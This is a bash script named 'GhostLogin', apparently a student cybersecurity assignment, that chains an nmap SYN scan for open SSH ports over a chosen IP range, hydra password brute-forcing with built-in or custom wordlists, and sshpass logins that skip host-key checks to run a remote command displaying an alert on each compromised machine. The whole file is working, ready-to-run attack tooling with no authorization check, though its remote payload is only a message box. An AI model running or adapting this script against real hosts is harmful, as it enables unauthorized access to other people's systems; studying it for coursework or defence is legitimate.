#!/bin/bash

# ==============================================================================
# Name:        Denis Yakov
# Student Code: s2
# Class Code:   TCB-2511
# Lecturer:     Ivan Blagoev
# ==============================================================================

# --- Color Definitions for Visual Feedback ---
GREEN='\033[0;32m'
RED='\033[0;31m'
NC='\033[0m' # No Color

# --- Adding an [Enter] button after every phase ---
INTERACTIVE_MODE=true

pause_phase() {
    if [[ "$INTERACTIVE_MODE" == "true" ]]; then
        printf "${GREEN}[*] Press [Enter] to continue...${NC}" && read -r
    fi
}


# ==============================================================================
# Step 1: Root Privilege Verification
# ==============================================================================
if [[ $EUID -ne 0 ]]; then
    echo -e "${RED}[!] Error: This framework requires administrative privileges.${NC}" ; sleep 1
    echo -e "${RED}    Please execute the script using 'sudo'.${NC}" ; sleep 1
    exit 1
fi

sleep 2

# Clear the terminal for a clean workspace layout
clear
echo "=================================================="
echo "                    GhostLogin                    "
echo "==================================================" ; sleep 1
echo "Developer:     Denis Yakov (Student: s2)" ; sleep 1
echo "Class:         TCB-2511" ; sleep 1
echo "Lecturer:      Ivan Blagoev" ; sleep 1
echo "--------------------------------------------------" 
echo -e "${GREEN}[+] Initializing framework.${NC}" ; sleep 1
echo "--------------------------------------------------"
pause_phase
echo ""
echo ""


# ==============================================================================
# Step 2 & 3: Dependency Verification & Auto-Installation
# ==============================================================================
sleep 1
echo "=================================================="
echo "        Dependency Verification & Setup           "
echo "==================================================" ; sleep 1

# Cross-System Package Manager Detection
if command -v apt-get &> /dev/null; then
    INSTALL_CMD="apt-get install -y"
    REFRESH_CMD="apt-get update -y"
elif command -v dnf &> /dev/null; then
    INSTALL_CMD="dnf install -y"
    REFRESH_CMD=""
elif command -v yum &> /dev/null; then
    INSTALL_CMD="yum install -y"
    REFRESH_CMD=""
else
    echo -e "${RED}[!] Error: Unrecognized package manager. Cannot automate installation.${NC}" ; sleep 1
    exit 1
fi

echo "[*] Verifying system dependencies..." ; sleep 1
REQUIRED_TOOLS=("nmap" "hydra" "sshpass")
MISSING_TOOLS=()

for tool in "${REQUIRED_TOOLS[@]}"; do
    if ! command -v "$tool" &> /dev/null; then
        MISSING_TOOLS+=("$tool")
    fi
done

if [ ${#MISSING_TOOLS[@]} -ne 0 ]; then
    echo "[*] Missing dependencies detected: ${MISSING_TOOLS[*]}" ; sleep 1
    echo "[*] Attempting automatic installation via system package manager..." ; sleep 1
    
    if [ -n "$REFRESH_CMD" ]; then
        echo "[*] Updating package repositories..." ; sleep 1
        $REFRESH_CMD &> /dev/null
    fi

    for tool in "${MISSING_TOOLS[@]}"; do
        echo "[*] Installing $tool..." ; sleep 1
        if $INSTALL_CMD "$tool" &> /dev/null; then
            echo -e "${GREEN}[+] Successfully installed $tool.${NC}" ; sleep 1
        else
            echo -e "${RED}[!] Error: Failed to install $tool automatically.${NC}" ; sleep 1
            exit 1
        fi
    done
else
    echo -e "${GREEN}[+] All required dependencies are present.${NC}" ; sleep 1
fi

# Step 4: Structured Workspace Directory Creation
WORKSPACE_DIR="./framework_output"
if [ ! -d "$WORKSPACE_DIR" ]; then
    mkdir -p "$WORKSPACE_DIR"
    echo -e "${GREEN}[+] Created workspace directory: $WORKSPACE_DIR${NC}" ; sleep 1
else
    echo "[*] Existing workspace directory detected: $WORKSPACE_DIR" ; sleep 1
fi

echo "--------------------------------------------------"
echo -e "${GREEN}[+] Environment validation phase complete.${NC}" ; sleep 1
echo "--------------------------------------------------"
pause_phase
echo ""
echo ""


# ==============================================================================
# Step 5: User Input and Validation
# ==============================================================================
sleep 1
echo "=================================================="
echo "              Target Configuration                "
echo "==================================================" ; sleep 1

validate_target_input() {
    local input="$1"

    if [[ -z "$input" ]]; then
        echo -e "${RED}[!] Error: Input cannot be empty.${NC}"
        return 1
    fi

    is_valid_octet() {
        local octet="$1"
        if (( octet >= 0 && octet <= 255 )) 2>/dev/null; then
            return 0
        else
            return 1
        fi
    }

    if [[ "$input" =~ ^([0-9]+)\.([0-9]+)\.([0-9]+)\.([0-9]+)-([0-9]+)\.([0-9]+)\.([0-9]+)\.([0-9]+)$ ]]; then
        local segments=("${BASH_REMATCH[@]}")
        for i in {1..8}; do
            if ! is_valid_octet "${segments[$i]}"; then
                echo -e "${RED}[!] Error: One or more octets fall outside the valid 0-255 range.${NC}"
                return 1
            fi
        done
        return 0
    fi

    if [[ "$input" =~ ^([0-9]+)\.([0-9]+)\.([0-9]+)\.([0-9]+)-([0-9]+)$ ]]; then
        local segments=("${BASH_REMATCH[@]}")
        for i in {1..5}; do
            if ! is_valid_octet "${segments[$i]}"; then
                echo -e "${RED}[!] Error: One or more octets fall outside the valid 0-255 range.${NC}"
                return 1
            fi
        done
        if (( ${segments[4]} > ${segments[5]} )); then
            echo -e "${RED}[!] Error: Range starting boundary cannot be greater than the ending boundary.${NC}"
            return 1
        fi
        return 0
    fi

    if [[ "$input" =~ ^([0-9]+)\.([0-9]+)\.([0-9]+)\.([0-9]+)/([0-9]+)$ ]]; then
        local segments=("${BASH_REMATCH[@]}")
        for i in {1..4}; do
            if ! is_valid_octet "${segments[$i]}"; then
                echo -e "${RED}[!] Error: One or more octets fall outside the valid 0-255 range.${NC}"
                return 1
            fi
        done
        local mask="${segments[5]}"
        if (( mask >= 0 && mask <= 32 )); then
            return 0
        else
            echo -e "${RED}[!] Error: Subnet mask routing prefix must be between 0 and 32.${NC}"
            return 1
        fi
    fi

    if [[ "$input" =~ ^([0-9]+)\.([0-9]+)\.([0-9]+)\.([0-9]+)$ ]]; then
        local segments=("${BASH_REMATCH[@]}")
        for i in {1..4}; do
            if ! is_valid_octet "${segments[$i]}"; then
                echo -e "${RED}[!] Error: One or more octets fall outside the valid 0-255 range.${NC}"
                return 1
            fi
        done
        return 0
    fi

    echo -e "${RED}[!] Error: Format unrecognized. Please check your syntax.${NC}"
    return 1
}

while true; do
    echo "Supported formats:"
    echo "  - Single IP"
    echo "  - CIDR Block"
    echo "  - Ranges"
    echo "--------------------------------------------------"
    printf "Enter target scope: "
    read -r USER_INPUT

    USER_INPUT=$(echo "$USER_INPUT" | xargs)

    if validate_target_input "$USER_INPUT"; then
        TARGET_SCOPE="$USER_INPUT"
        break
    else
        echo -e "${RED}[*] Input validation failed. Please try again.${NC}" ; sleep 1
        echo "--------------------------------------------------"
        echo ""
    fi
done

echo "--------------------------------------------------"
echo -e "${GREEN}[+] Target scope successfully locked: $TARGET_SCOPE${NC}" ; sleep 1
echo "--------------------------------------------------"
pause_phase
echo ""
echo ""


# ==============================================================================
# Step 6: Targeted SSH Service Discovery
# ==============================================================================
sleep 1
echo "=================================================="
echo "            Network Service Scanning              "
echo "==================================================" ; sleep 1
echo "[*] Launching balanced Nmap scan against target scope..." ; sleep 1
echo "[*] Target Scope: $TARGET_SCOPE" ; sleep 1
echo "[*] Optimization: Port 22 | Stealth SYN Scan | Timing T4" ; sleep 1
echo "--------------------------------------------------"

SCAN_OUTPUT="$WORKSPACE_DIR/ssh_discover.gnmap"
nmap -sS -p 22 -T4 --open -oG "$SCAN_OUTPUT" "$TARGET_SCOPE" > /dev/null

SSH_TARGETS=($(grep "22/open/tcp" "$SCAN_OUTPUT" | awk '{print $2}'))

if [ ${#SSH_TARGETS[@]} -eq 0 ]; then
    echo -e "${RED}[!] Error: No active hosts with open SSH services (Port 22) discovered.${NC}" ; sleep 1
    echo "[*] Cleaning execution artifacts..."
    rm -f "$SCAN_OUTPUT"
    echo "--------------------------------------------------"
    echo -e "${RED}[!] Exiting framework.${NC}"
    exit 1
fi

echo -e "${GREEN}[+] Discovered Alive Targets with Active SSH Services:${NC}" ; sleep 1
for ip in "${SSH_TARGETS[@]}"; do
    echo "    --> Target IP: $ip  |  Service: SSH (Port 22/TCP)" ; sleep 1
done
echo "--------------------------------------------------"

TARGETS_STATE_FILE="$WORKSPACE_DIR/live_ssh_hosts.txt"
printf "%s\n" "${SSH_TARGETS[@]}" > "$TARGETS_STATE_FILE"

echo -e "${GREEN}[+] Discovery completed. Target state file generated.${NC}" ; sleep 1
echo "--------------------------------------------------"
pause_phase
echo ""
echo ""


# ==============================================================================
# Step 7: Credential Source Selection
# ==============================================================================
sleep 1
echo "=================================================="
echo "           Credential Source Selection            "
echo "==================================================" ; sleep 1

DEFAULT_USER_LIST="$WORKSPACE_DIR/default_users.txt"
DEFAULT_PASS_LIST="$WORKSPACE_DIR/default_passwords.txt"

generate_builtin_lists() {
    cat << EOF > "$DEFAULT_USER_LIST"
kali
EOF
    cat << EOF > "$DEFAULT_PASS_LIST"
kali
EOF
}

FINAL_USER_LIST=""
FINAL_PASS_LIST=""

while true; do
    echo "Select Credential Strategy:"
    echo "  [1] Use framework built-in default dictionaries"
    echo "  [2] Provide custom local user and password wordlists"
    echo "--------------------------------------------------"
    printf "Enter choice (1 or 2): "
    read -r STRATEGY_CHOICE
    STRATEGY_CHOICE=$(echo "$STRATEGY_CHOICE" | xargs)

    if [[ "$STRATEGY_CHOICE" == "1" ]]; then
        echo "[*] Initializing dynamic built-in dictionaries..." ; sleep 1
        generate_builtin_lists
        
        FINAL_USER_LIST="$DEFAULT_USER_LIST"
        FINAL_PASS_LIST="$DEFAULT_PASS_LIST"
        break

    elif [[ "$STRATEGY_CHOICE" == "2" ]]; then
        echo ""
        echo "[*] Custom Wordlist Verification Mode Activated."
        echo "--------------------------------------------------"
        
        while true; do
            printf "Enter full path to custom USERNAME wordlist: "
            read -r CUSTOM_USER_PATH
            CUSTOM_USER_PATH=$(echo "$CUSTOM_USER_PATH" | xargs)

            if [[ -z "$CUSTOM_USER_PATH" ]]; then
                echo -e "${RED}[!] Error: Path cannot be empty.${NC}" ; sleep 1
                continue
            fi

            if [[ -f "$CUSTOM_USER_PATH" ]]; then
                FINAL_USER_LIST="$CUSTOM_USER_PATH"
                echo -e "${GREEN}[+] Verified: Username wordlist located.${NC}" ; sleep 1
                break
            fi
            echo -e "${RED}[!] Error: File not found: '$CUSTOM_USER_PATH'${NC}" ; sleep 1
        done

        while true; do
            printf "Enter full path to custom PASSWORD wordlist: "
            read -r CUSTOM_PASS_PATH
            CUSTOM_PASS_PATH=$(echo "$CUSTOM_PASS_PATH" | xargs)

            if [[ -z "$CUSTOM_PASS_PATH" ]]; then
                echo -e "${RED}[!] Error: Path cannot be empty.${NC}" ; sleep 1
                continue
            fi

            if [[ -f "$CUSTOM_PASS_PATH" ]]; then
                FINAL_PASS_LIST="$CUSTOM_PASS_PATH"
                echo -e "${GREEN}[+] Verified: Password wordlist located.${NC}" ; sleep 1
                break
            fi
            echo -e "${RED}[!] Error: File not found: '$CUSTOM_PASS_PATH'${NC}" ; sleep 1
        done
        break

    else
        echo -e "${RED}[!] Error: Invalid selection. Please type '1' or '2'.${NC}" ; sleep 1
        echo "--------------------------------------------------"
        echo ""
    fi
done

echo "--------------------------------------------------"
echo -e "${GREEN}[+] Credential setup complete.${NC}"
echo "    -> Users Vector:     $FINAL_USER_LIST"
echo "    -> Passwords Vector: $FINAL_PASS_LIST"
echo "--------------------------------------------------"
pause_phase
echo ""
echo ""


# ==============================================================================
# Step 8: Brute forcing
# ==============================================================================
sleep 1
echo "=================================================="
echo "           Starting Brute-force process           "
echo "==================================================" ; sleep 1

LIVE_HOSTS_FILE="$WORKSPACE_DIR/live_ssh_hosts.txt"
SESSION_REPORT="$WORKSPACE_DIR/credential_report.log"
FOUND_CREDENTIALS_FILE="$WORKSPACE_DIR/active_sessions.txt"

if [[ ! -f "$LIVE_HOSTS_FILE" ]]; then
    echo -e "${RED}[!] Error: Missing live target state file.${NC}" ; sleep 1
    exit 1
fi

mapfile -t TARGET_POOL < "$LIVE_HOSTS_FILE"

if [[ ${#TARGET_POOL[@]} -eq 0 ]]; then
    echo -e "${RED}[!] Error: The live target host inventory is empty.${NC}" ; sleep 1
    exit 1
fi

echo "[*] State file loaded. Processing ${#TARGET_POOL[@]} targets..." ; sleep 1
echo "--------------------------------------------------"

> "$FOUND_CREDENTIALS_FILE"
> "$SESSION_REPORT"

SUCCESS_COUNT=0
FAILURE_COUNT=0

for CURRENT_TARGET in "${TARGET_POOL[@]}"; do
    echo "[*] Target: $CURRENT_TARGET" 
    TEMP_OUTPUT="$WORKSPACE_DIR/temp_${CURRENT_TARGET}.raw"

    hydra -L "$FINAL_USER_LIST" -P "$FINAL_PASS_LIST" -t 4 -f -V "$CURRENT_TARGET" ssh > "$TEMP_OUTPUT" 2>&1
    
    if grep -F -q "[22][ssh]" "$TEMP_OUTPUT"; then
        echo -e "${GREEN}[+] Success found on: $CURRENT_TARGET${NC}" ; sleep 1
        ((SUCCESS_COUNT++))

        EXTRACTED_DATA=$(grep -F "[22][ssh]" "$TEMP_OUTPUT")
        
        echo "Target: $CURRENT_TARGET | Data: $EXTRACTED_DATA" >> "$FOUND_CREDENTIALS_FILE"
        echo "Host: $CURRENT_TARGET -> Status: SUCCESS" >> "$SESSION_REPORT"
    else
        echo -e "${RED}[-] No credentials found on: $CURRENT_TARGET${NC}" ; sleep 1
        ((FAILURE_COUNT++))
        echo "Host: $CURRENT_TARGET -> Status: NO_MATCH_OR_FAILED" >> "$SESSION_REPORT"
    fi
    
    if [[ -f "$TEMP_OUTPUT" ]]; then
        rm -f "$TEMP_OUTPUT"
    fi
    echo "--------------------------------------------------"
    sleep 0.5
done

echo -e "${GREEN}[+] Sequential credential testing complete.${NC}" ; sleep 1
echo "    -> Successes: $SUCCESS_COUNT | Failures: $FAILURE_COUNT"
echo "    -> Logs:      $SESSION_REPORT"
echo "--------------------------------------------------"

if [[ $SUCCESS_COUNT -eq 0 ]]; then
    echo -e "${RED}[-] No valid active sessions identified across target infrastructure.${NC}" ; sleep 1
    echo "[*] Triggering automated workspace environmental cleanup..." ; sleep 1
    rm -f "$SCAN_OUTPUT"
    rm -f "$WORKSPACE_DIR"/live_ssh_hosts.txt
    rm -f "$DEFAULT_USER_LIST" "$DEFAULT_PASS_LIST"
    echo "--------------------------------------------------"
    echo -e "${GREEN}[+] Framework cleanup finalized. Audit complete.${NC}"
    echo "================================================--"
    echo ""
    exit 0
fi

pause_phase
echo ""
echo ""


# ==============================================================================
# Step 9: Automated Target Session Connection and Proof of concept
# ==============================================================================
sleep 1
echo "=================================================="
echo "        Remote Connection & Alert Delivery        "
echo "==================================================" ; sleep 1

EXECUTION_LOG="$WORKSPACE_DIR/remote_execution_summary.log"

if [[ ! -f "$FOUND_CREDENTIALS_FILE" ]]; then
    echo -e "${RED}[!] Error: Missing active sessions file.${NC}" ; sleep 1
    exit 1
fi

mapfile -t VALID_SESSIONS < "$FOUND_CREDENTIALS_FILE"

if [[ ${#VALID_SESSIONS[@]} -eq 0 ]]; then
    echo -e "${RED}[!] Error: No valid session credentials found to connect to.${NC}" ; sleep 1
    echo "--------------------------------------------------"
    exit 1
fi

> "$EXECUTION_LOG"
echo "[*] Connecting to ${#VALID_SESSIONS[@]} validated targets..." ; sleep 1
echo "--------------------------------------------------"

CONNECTED_COUNT=0
FAILED_CONN_COUNT=0

for SESSION_LINE in "${VALID_SESSIONS[@]}"; do
    [[ -z "$SESSION_LINE" ]] && continue

    TARGET_IP=$(echo "$SESSION_LINE" | awk -F '|' '{print $1}' | awk '{print $2}')
    DATA_SEGMENT=$(echo "$SESSION_LINE" | awk -F '|' '{print $2}')
    REMOTE_USER=$(echo "$DATA_SEGMENT" | awk -F 'login:' '{print $2}' | awk '{print $1}')
    REMOTE_PASS=$(echo "$DATA_SEGMENT" | awk -F 'password:' '{print $2}' | awk '{print $1}')

    echo "[*] Connecting to Target: $TARGET_IP as ($REMOTE_USER)..."
    SESSION_TEMP_LOG="$WORKSPACE_DIR/temp_exec_${TARGET_IP}.log"

    REMOTE_COMMAND="export DISPLAY=:0.0; \
                export XAUTHORITY=/home/kali/.Xauthority; \
                echo 'Presence Established'; \
                nohup xmessage -center -buttons 'ACKNOWLEDGE AUDIT:0' -title 'UNKNOWN PRESENCE DETECTED' \
                \"[!] ALERT \
                \
                You were successfully striked by the GhostLogin Framework. \
                \
                Active Session Verified Live: \$(date)\" >/dev/null 2>&1 & \
                echo '[+] Remote graphical alert delivered successfully.'"
    
    sshpass -p "$REMOTE_PASS" ssh -o StrictHostKeyChecking=no \
    -o UserKnownHostsFile=/dev/null "$REMOTE_USER@$TARGET_IP" \
    "$REMOTE_COMMAND" > "$SESSION_TEMP_LOG" 2>&1
    
    CONN_EXIT_STATUS=$?

    if [[ $CONN_EXIT_STATUS -eq 0 ]]; then
        echo -e "${GREEN}[+] Success: Graphical dialog box triggered on $TARGET_IP${NC}" ; sleep 1
        ((CONNECTED_COUNT++))
        echo "Host: $TARGET_IP ($REMOTE_USER) -> Status: SUCCESS" >> "$EXECUTION_LOG"
        cat "$SESSION_TEMP_LOG" > "$WORKSPACE_DIR/${TARGET_IP}_proof.txt"
    else
        echo -e "${RED}[!] Error: Connection failed on $TARGET_IP (Code: $CONN_EXIT_STATUS)${NC}" ; sleep 1
        ((FAILED_CONN_COUNT++))
        echo "Host: $TARGET_IP ($REMOTE_USER) -> Status: FAILED" >> "$EXECUTION_LOG"
    fi

    if [[ -f "$SESSION_TEMP_LOG" ]]; then
        rm -f "$SESSION_TEMP_LOG"
    fi
    echo "--------------------------------------------------"
done

if [[ $CONNECTED_COUNT -eq 0 ]]; then
    echo -e "${RED}[-] Error: Failed to establish an active session on any validated target node.${NC}" ; sleep 1
    echo "[*] Triggering automated workspace environmental cleanup..." ; sleep 1
    rm -f "$SCAN_OUTPUT"
    rm -f "$WORKSPACE_DIR"/live_ssh_hosts.txt
    rm -f "$DEFAULT_USER_LIST" "$DEFAULT_PASS_LIST"
    echo "--------------------------------------------------"
    echo -e "${GREEN}[+] Framework cleanup finalized. Audit complete.${NC}"
    echo "================================================--"
    echo ""
    exit 1
else
    echo -e "${GREEN}[+] Remote delivery execution completed.${NC}" ; sleep 1
    echo "--------------------------------------------------"
fi

pause_phase
echo ""
echo ""


# ==============================================================================
# Step 10: Post-Execution Final Audit Screen
# ==============================================================================
sleep 1
echo "=================================================="
echo "              Final Execution Audit               "
echo "==================================================" ; sleep 1
echo "Timestamp: $(date '+%Y-%m-%d %H:%M:%S')"
echo "--------------------------------------------------"

if [[ -f "$EXECUTION_LOG" ]]; then
    SUCCESSFUL_HOSTS=$(grep "Status: SUCCESS" "$EXECUTION_LOG" | awk '{print $2}' | sort -u)
    
    if [[ -n "$SUCCESSFUL_HOSTS" ]]; then
        echo -e "${GREEN}[+] Command evidence verified on the following nodes:${NC}" ; sleep 1
        echo "--------------------------------------------------"
        
        echo "$SUCCESSFUL_HOSTS" | while read -r IP; do
            USER_INFO=$(grep "Host: $IP" "$EXECUTION_LOG" | awk -F '(' '{print $2}' | awk -F ')' '{print $1}' | head -n 1 | tr -d '\n\r')
            PROOF_FILE="$WORKSPACE_DIR/${IP}_proof.txt"
            
            echo "    Node: $IP"
            echo "    ├── Authentication: Verified ($USER_INFO)"
            echo "    └── Live Evidence Retrieved From Target:"
            
            if [[ -f "$PROOF_FILE" ]]; then
                grep -v "Permanently added" "$PROOF_FILE" | sed 's/^/        /'
            else
                echo -e "${RED}        [!] Evidence log missing.${NC}"
            fi
            echo "--------------------------------------------------"
            
            sleep 1
            
        done
    else
        echo -e "${RED}[-] No commands successfully executed on targets.${NC}"
        echo "--------------------------------------------------"
    fi
else
    echo -e "${RED}[!] Error: Remote execution summary log not found.${NC}"
    echo "--------------------------------------------------"
fi

# Clean up temporary local files
rm -f "$SCAN_OUTPUT"
rm -f "$WORKSPACE_DIR"/*_proof.txt
rm -f "$WORKSPACE_DIR"/live_ssh_hosts.txt
rm -f "$DEFAULT_USER_LIST" "$DEFAULT_PASS_LIST"

echo -e "${GREEN}[+] Framework cleanup finalized. Audit complete.${NC}"
echo "=================================================="
echo ""
